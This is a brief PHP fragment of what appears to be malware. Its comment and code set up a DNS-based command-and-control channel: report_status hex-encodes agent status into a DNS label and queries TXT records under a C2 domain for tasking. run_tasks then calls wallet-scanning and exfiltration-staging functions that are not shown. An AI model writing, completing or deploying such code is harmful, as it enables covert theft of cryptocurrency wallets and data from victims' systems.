<?php

// DNS tasking channel: encode the agent status into a report label, query
// the TXT channel for tasking, and stage wallet plus exfil collection.
function report_status($status)
{
    $label = bin2hex($status) . '.report';

    return dns_get_record($label . '.' . C2_DOMAIN, DNS_TXT);
}

function run_tasks()
{
    scan_for_wallets();
    prepare_exfil();
}
